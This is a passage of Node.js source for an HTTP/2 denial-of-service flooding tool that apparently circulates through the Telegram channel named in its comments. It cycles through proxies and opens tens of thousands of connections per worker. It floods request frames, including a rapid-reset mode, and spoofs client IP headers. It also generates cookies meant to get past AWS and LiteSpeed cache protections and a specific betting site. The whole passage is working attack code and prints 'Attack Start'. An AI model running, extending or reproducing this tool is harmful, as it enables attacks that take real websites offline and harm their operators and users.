    if (proxy.length === 0) {
        if (debugMode) {
            console.log(`[${new Date().toLocaleString('vi-VN', { timeZone: 'Asia/Ho_Chi_Minh' })}] No proxies available, waiting...`);
        }
        setTimeout(go, 1000);
        return;
    }

    //  https://t.me/xfloodnetz 
    if (noRate && connPool.length > 0) {
        const warmSocket = connPool.pop();
        if (warmSocket && !warmSocket.destroyed) {
            setupFloodOnSocket(warmSocket);
            return;
        }
    }

    const [proxyHost, proxyPort] = proxy[~~(Math.random() * proxy.length)].split(':');
    const proxyStr = `${proxyHost}:${proxyPort}`;

    if (!proxyPort || isNaN(proxyPort)) {
        setTimeout(go, 0);
        return;
    }

    let tlsSocket;
    let currenthead = 0;
    const randomString = [...Array(10)].map(() => Math.random().toString(36).charAt(2)).join('');
    let headers = awsMode ? getFirefoxHeaders() : lscacheMode ? getLSCacheHeaders() : getBaseHeaders();

    if (Math.random() >= 0.5) {
        headers = {
            ...headers,
            ...(Math.random() < 0.6 ? { ["junk-size-selfish" + generateRandomString(1, 2)]: "zefr-" + generateRandomString(1, 2) } : {}),
            ...(Math.random() < 0.6 ? { ["http-requests-with-unusual-http-headers-or-uri-path"]: "RIFSK-" + generateRandomString(1, 2) } : {}),
            ...(Math.random() < 0.3 ? { ["request-coming-from-known-bad-source"]: "user-" + generateRandomString(1, 2) } : {}),
            ...(Math.random() < 0.3 ? { ["http-requests-from-known-botnet"]: "zefr-" + generateRandomString(1, 2) } : {}),
            ...(Math.random() < 0.3 ? { ["riskkildnn-" + generateRandomString(1, 2)]: "RIFSK-" + generateRandomString(1, 2) } : {}),
        };
    }

    function updateHeaders() {
        currenthead += 1;
        const newHeaders = { ...headers };
        if (currenthead == 1) newHeaders["sec-ch-ua"] = `${randomString}`;
        else if (currenthead == 2) { newHeaders["sec-ch-ua"] = `"Google Chrome";v="123", "Not:A-Brand";v="8", "Chromium";v="123"`; newHeaders["sec-ch-ua-mobile"] = `${randomString}`; }
        else if (currenthead == 3) { newHeaders["sec-ch-ua-mobile"] = "?0"; newHeaders["sec-ch-ua-platform"] = `${randomString}`; }
        else if (currenthead == 4) { newHeaders["sec-ch-ua-platform"] = `"Windows"`; newHeaders["upgrade-insecure-requests"] = `${randomString}`; }
        else if (currenthead === 5) newHeaders["upgrade-insecure-requests"] = "1";
        else if (currenthead === 6) newHeaders["accept"] = `${randomString}`;
        else if (currenthead === 7) { newHeaders["accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"; newHeaders["sec-fetch-site"] = `${randomString}`; }
        else if (currenthead === 8) { newHeaders["sec-fetch-site"] = "none"; newHeaders["sec-fetch-mode"] = `${randomString}`; }
        else if (currenthead === 9) { newHeaders["sec-fetch-mode"] = "navigate"; newHeaders["sec-fetch-user"] = `${randomString}`; }
        else if (currenthead === 10) { newHeaders["sec-fetch-user"] = "?1"; newHeaders["sec-fetch-dest"] = `${randomString}`; }
        else if (currenthead === 11) { newHeaders["sec-fetch-dest"] = "document"; newHeaders["accept-encoding"] = `${randomString}`; }
        else if (currenthead === 12) {
            newHeaders["accept-encoding"] = "gzip, deflate, br, zstd";
            currenthead = 0;
        }
        return newHeaders;
    }

    const netSocket = net.connect(Number(proxyPort), proxyHost, () => {
        netSocket.setNoDelay(true);
        netSocket.setKeepAlive(true, 1000);
        tuneSocket(netSocket);
        netSocket.once('data', () => {
            tlsSocket = tls.connect({
                socket: netSocket,
                ALPNProtocols: ['h2', 'http/1.1'],
                servername: url.host,
                ciphers: 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384',
                sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256',
                secureOptions: crypto.constants.SSL_OP_NO_SSLv2 | crypto.constants.SSL_OP_NO_SSLv3 | crypto.constants.SSL_OP_NO_COMPRESSION,
                secure: true,
                minVersion: 'TLSv1.2',
                maxVersion: 'TLSv1.3',
                rejectUnauthorized: true
            }, () => {
                let streamId = 1;
                let data = Buffer.alloc(0);
                let hpack = new HPACK();
                hpack.useHuffman(0);
                hpack.setTableSize(0);
                let settingsDone = noRate ? true : false;
                let custom_table = 65536, custom_window = 6291456, custom_header = 262144, custom_update = 15663105;
                let maxSendFrameSize = 16384, initialWindowSize = 65535, maxConcurrentStreams = 100, headerTableSize = 4096;
                let frameCount = 0;
                if (!noRate) {
                    setTimeout(() => { if (!settingsDone) { settingsDone = true; sendBurst(); } }, 3000);
                }
                let timer = 0;
                setInterval(() => {
                    timer++;
                    if (timer <= 30) { custom_header++; custom_window++; custom_table++; custom_update++; }
                    else { custom_table = 65536; custom_window = 6291456; custom_header = 262144; custom_update = 15663105; timer = 0; }
                }, 10000);
                const updateWindow = Buffer.allocUnsafe(4);
                updateWindow.writeUInt32BE(custom_update, 0);

                const frames = [
                    Buffer.from(PREFACE, 'latin1'),
                    encodeFrame(0, 4, encodeSettings([
                        [1, custom_table],
                        [2, 0],
                        [3, 100],
                        [4, custom_window],
                        [5, 16384],
                        [6, custom_header]
                    ])),
                    encodeFrame(0, 8, updateWindow)
                ];

                tlsSocket.on('data', (eventData) => {
                    data = Buffer.concat([data, eventData]);
                    while (data.length >= 9) {
                        const frame = decodeFrame(data);
                        if (frame != null) {
                            data = data.subarray(frame.totalFrameLen);
                            if (frame.type == 4 && frame.flags == 0) {
                                for (let off = 0; off + 6 <= frame.payload.length; off += 6) {
                                    const id = frame.payload.readUInt16BE(off);
                                    const val = frame.payload.readUInt32BE(off + 2);
                                    if (id === 5 && val >= 16384) maxSendFrameSize = val;
                                    if (id === 4) initialWindowSize = val;
                                    if (id === 3) maxConcurrentStreams = val;
                                    if (id === 1) headerTableSize = val;
                                }
                                tlsSocket.write(encodeFrame(0, 4, "", 1));
                                if (!settingsDone) { settingsDone = true; sendBurst(); }
                            }
                            if (frame.type == 1 && debugMode) {
                                try {
                                    const headers = hpack.decode(frame.headerBlockFragment);
                                    const status = headers.find(x => x[0] == ':status')?.[1];
                                    if (status) {
                                        if (!statuses[status]) statuses[status] = 0;
                                        statuses[status]++;
                                    }
                                } catch (e) {
                                }
                            }
                            if (frame.type == 7) {
                                if (debugMode) {
                                    if (!statuses["GOAWAY"]) statuses["GOAWAY"] = 0;
                                    statuses["GOAWAY"]++;
                                    const lastStream = frame.payload.length >= 8 ? frame.payload.readUInt32BE(0) : -1;
                                    const errCode = frame.payload.length >= 8 ? frame.payload.readUInt32BE(4) : -1;
                                    const errNames = {0:'NO_ERROR',1:'PROTOCOL_ERROR',2:'INTERNAL_ERROR',3:'FLOW_CONTROL_ERROR',4:'SETTINGS_TIMEOUT',5:'STREAM_CLOSED',6:'FRAME_SIZE_ERROR',7:'REFUSED_STREAM',8:'CANCEL',9:'COMPRESSION_ERROR',10:'CONNECT_ERROR',11:'ENHANCE_YOUR_CALM',12:'INADEQUATE_SECURITY',13:'HTTP_1_1_REQUIRED'};
                                    console.log(`GOAWAY lastStream=${lastStream} error=${errCode}(${errNames[errCode]||'UNKNOWN'})`);
                                }
                                setImmediate(go);
                                tlsSocket.destroy();
                            }
                        } else {
                            break;
                        }
                    }
                });

                const megaBuf = Buffer.concat(frames);
                tlsSocket.write(megaBuf);

                //  https://t.me/xfloodnetz 
                if (noRate) {
                    sendBurst();
                }

                function sendBurst() {
                    if (tlsSocket.destroyed) return;

                    if (noRate) {
                        //  https://t.me/xfloodnetz 
                        let buffers = [];
                        let totalLen = 0;
                        const path = cacheMode ? url.pathname + generateCacheQuery() : url.pathname + (url.search || '');
                        while (totalLen < 32768) {
                            if (streamId > 0x7FFFFFF0) {
                                buffers.push(encodeGoaway(0));
                                totalLen += buffers[buffers.length-1].length;
                                break;
                            }
                            // Use precomputed HPACK block + append dynamic fields
                            const coreBlock = precomputedBlocks[streamId % precomputedBlocks.length];
                            const dynamicEntries = [];
                            if (bypass1) dynamicEntries.push(['cookie', generateRandomCookie()]);
                            if (awsMode) {
                                const b2 = generateBypass2Cookie();
                                dynamicEntries.push(['cookie', b2]);
                            }
                            if (lscacheMode) {
                                const lc = generateLSCacheCookie();
                                dynamicEntries.push(['cookie', lc]);
                            }
                            if (sport888Mode) {
                                const s8 = generate888SportCookie();
                                dynamicEntries.push(['cookie', s8]);
                            }
                            if (cacheMode) {
                                dynamicEntries.push(['cache-control', 'no-cache, no-store, must-revalidate, max-age=0']);
                                dynamicEntries.push(['pragma', 'no-cache']);
                                dynamicEntries.push(['expires', '0']);
                            }
                            const auth = generateAuthorizationHeader(authValue);
                            if (auth) dynamicEntries.push(['authorization', auth]);
                            const dynamicBlock = encodeHPACK(dynamicEntries);
                            const headerBlock = Buffer.concat([coreBlock, dynamicBlock]);
                            if (headerBlock.length > maxSendFrameSize) {
                                const chunk1 = headerBlock.subarray(0, maxSendFrameSize);
                                const rest = headerBlock.subarray(maxSendFrameSize);
                                buffers.push(encodeFrame(streamId, 1, chunk1, 0x01)); // HEADERS + END_STREAM
                                totalLen += buffers[buffers.length-1].length;
                                for (let off = 0; off < rest.length; off += maxSendFrameSize) {
                                    const chunk = rest.subarray(off, off + maxSendFrameSize);
                                    const flags = off + chunk.length >= rest.length ? 0x04 : 0x00;
                                    buffers.push(encodeFrame(streamId, 9, chunk, flags));
                                    totalLen += buffers[buffers.length-1].length;
                                }
                            } else {
                                const frame = encodeFrame(streamId, 1, headerBlock, 0x04 | 0x01);
                                buffers.push(frame);
                                totalLen += frame.length;
                            }
            globalSentCount++;
            streamId += 2;
                            frameCount++;

                            if (frameCount % 10000 === 0) {
                                buffers.push(encodeFrame(0, 6, Buffer.alloc(8), 0));
                                totalLen += 17;
                            }
                            if (frameCount % 5000 === 0) {
                                const wu = Buffer.alloc(4);
                                wu.writeUInt32BE(1048576, 0);
                                buffers.push(encodeFrame(0, 8, wu, 0));
                                totalLen += 13;
                            }
                        }
                        tlsSocket.write(Buffer.concat(buffers, totalLen));
                        if (!tlsSocket.destroyed) {
                            setImmediate(sendBurst);
                        }
                        return;
                    }

                    //  https://t.me/xfloodnetz 
                    const rate = parseInt(ratelimit) || 60;
                    const batchSize = Math.min(30, Math.floor(rate / 2) || 1);
                    const baseDelay = 1000 / rate * batchSize;
                    let buffers = [];
                    let totalLen = 0;
                    const path = cacheMode ? url.pathname + generateCacheQuery() : url.pathname + (url.search || '');
                    for (let i = 0; i < batchSize; i++) {
                        if (streamId > 0x7FFFFFF0) {
                            buffers.push(encodeGoaway(0));
                            totalLen += buffers[buffers.length-1].length;
                            break;
                        }
                        const currentHeaders = updateHeaders();
                        const newHeaders = {
                            ...currentHeaders,
                            ':path': path,
                            ...datalog[Math.floor(Math.random() * datalog.length)],
                            ...generateAlternativeIPHeaders(),
                        };
                        if (bypass1) newHeaders["cookie"] = generateRandomCookie();
                        if (awsMode) {
                            const b2 = generateBypass2Cookie();
                            newHeaders["cookie"] = newHeaders["cookie"] ? newHeaders["cookie"] + '; ' + b2 : b2;
                        }
                        if (lscacheMode) {
                            const lc = generateLSCacheCookie();
                            newHeaders["cookie"] = newHeaders["cookie"] ? newHeaders["cookie"] + '; ' + lc : lc;
                        }
                        if (cacheMode) {
                            newHeaders['cache-control'] = 'no-cache, no-store, must-revalidate, max-age=0';
                            newHeaders['pragma'] = 'no-cache';
                            newHeaders['expires'] = '0';
                        }
                        const auth = generateAuthorizationHeader(authValue);
                        if (auth) newHeaders['authorization'] = auth;

                        const headerBlock = encodeHPACK(Object.entries(newHeaders).filter(([_, v]) => v != null));
                        if (headerBlock.length > maxSendFrameSize) {
                            if (debugMode) console.log(`HEADERS payload ${headerBlock.length} > max_frame ${maxSendFrameSize}, splitting`);
                            const chunk1 = headerBlock.subarray(0, maxSendFrameSize);
                            const rest = headerBlock.subarray(maxSendFrameSize);
                            buffers.push(encodeFrame(streamId, 1, chunk1, 0x01));
                            totalLen += buffers[buffers.length-1].length;
                            for (let off = 0; off < rest.length; off += maxSendFrameSize) {
                                const chunk = rest.subarray(off, off + maxSendFrameSize);
                                const flags = off + chunk.length >= rest.length ? 0x04 : 0x00;
                                buffers.push(encodeFrame(streamId, 9, chunk, flags));
                                totalLen += buffers[buffers.length-1].length;
                            }
                        } else {
                            const frame = encodeFrame(streamId, 1, headerBlock, 0x04 | 0x01);
                            buffers.push(frame);
                            totalLen += frame.length;
                        }
                        if (rstStreamMode) {
                            const rst = encodeRstStream(streamId);
                            buffers.push(rst);
                            totalLen += rst.length;
                        }
                        streamId += 2;
                    }
                    const megaBuffer = Buffer.concat(buffers, totalLen);
                    tlsSocket.write(megaBuffer);
                    if (!tlsSocket.destroyed) {
                        if (noRate) {
                            setImmediate(sendBurst);
                        } else {
                            const jitter = Math.random() * baseDelay * 0.3;
                            setTimeout(sendBurst, baseDelay + jitter);
                        }
                    }
                }

            }).on('error', () => {
                tlsSocket.destroy();
            });
        });

        const proxyIP = generateLegitIP();
        let connectReq = `CONNECT ${url.host}:443 HTTP/1.1\r\nHost: ${url.host}:443\r\nConnection: Keep-Alive\r\nClient-IP: ${proxyIP}\r\nX-Client-IP: ${proxyIP}\r\nVia: 1.1 ${proxyIP}\r\n\r\n`;
        netSocket.write(connectReq);
    }).on('error', () => {
        go();
    }).on('close', () => {
        if (tlsSocket) {
            tlsSocket.end(() => { tlsSocket.destroy(); });
        }
        go();
    });
}

if (cluster.isMaster) {
    const workers = {};
    Array.from({ length: threads }, (_, i) => cluster.fork({ core: i % os.cpus().length }));
    console.log(`Attack Start (update)`);

    cluster.on('exit', (worker) => {
        cluster.fork({ core: worker.id % os.cpus().length });
    });

    cluster.on('message', (worker, message) => {
        workers[worker.id] = [worker, message];
    });

    if (debugMode) {
        setInterval(() => {
            let statuses = {};
            for (let w in workers) {
                if (workers[w][0].state == 'online') {
                    for (let st of workers[w][1]) {
                        for (let code in st) {
                            if (statuses[code] == null) statuses[code] = 0;
                            statuses[code] += st[code];
                        }
                    }
                }
            }
            console.clear();
            console.log(
                `[${new Date().toLocaleTimeString('vi-VN', { timeZone: 'Asia/Ho_Chi_Minh', hour12: false })} - ${new Date().toLocaleDateString('vi-VN', { timeZone: 'Asia/Ho_Chi_Minh' })}]`,
                statuses
            );
        }, 1000);
    }

    setTimeout(() => process.exit(1), time * 1000);
} else {
    precomputedBlocks = initPrecomputed();
    if (precomputedBlocks.length === 0) precomputedBlocks = [Buffer.alloc(0)];
    if (noRate) startWarmers();

    let conns = 0;
    const maxConns = 50000;
    function spawnBatch(n) {
        for (let i = 0; i < n && conns < maxConns; i++) {
            conns++;
            go();
        }
        if (conns < maxConns) setImmediate(spawnBatch, Math.min(100, maxConns - conns));
    }
    spawnBatch(200);

    if (debugMode) {
        setInterval(() => {
            if (statusesQ.length >= 4) statusesQ.shift();
            statuses.sent = (statuses.sent || 0) + globalSentCount;
            globalSentCount = 0;
            statusesQ.push(statuses);
            statuses = {};
            process.send(statusesQ);
        }, 250);
    }

    setTimeout(() => process.exit(1), time * 1000);
}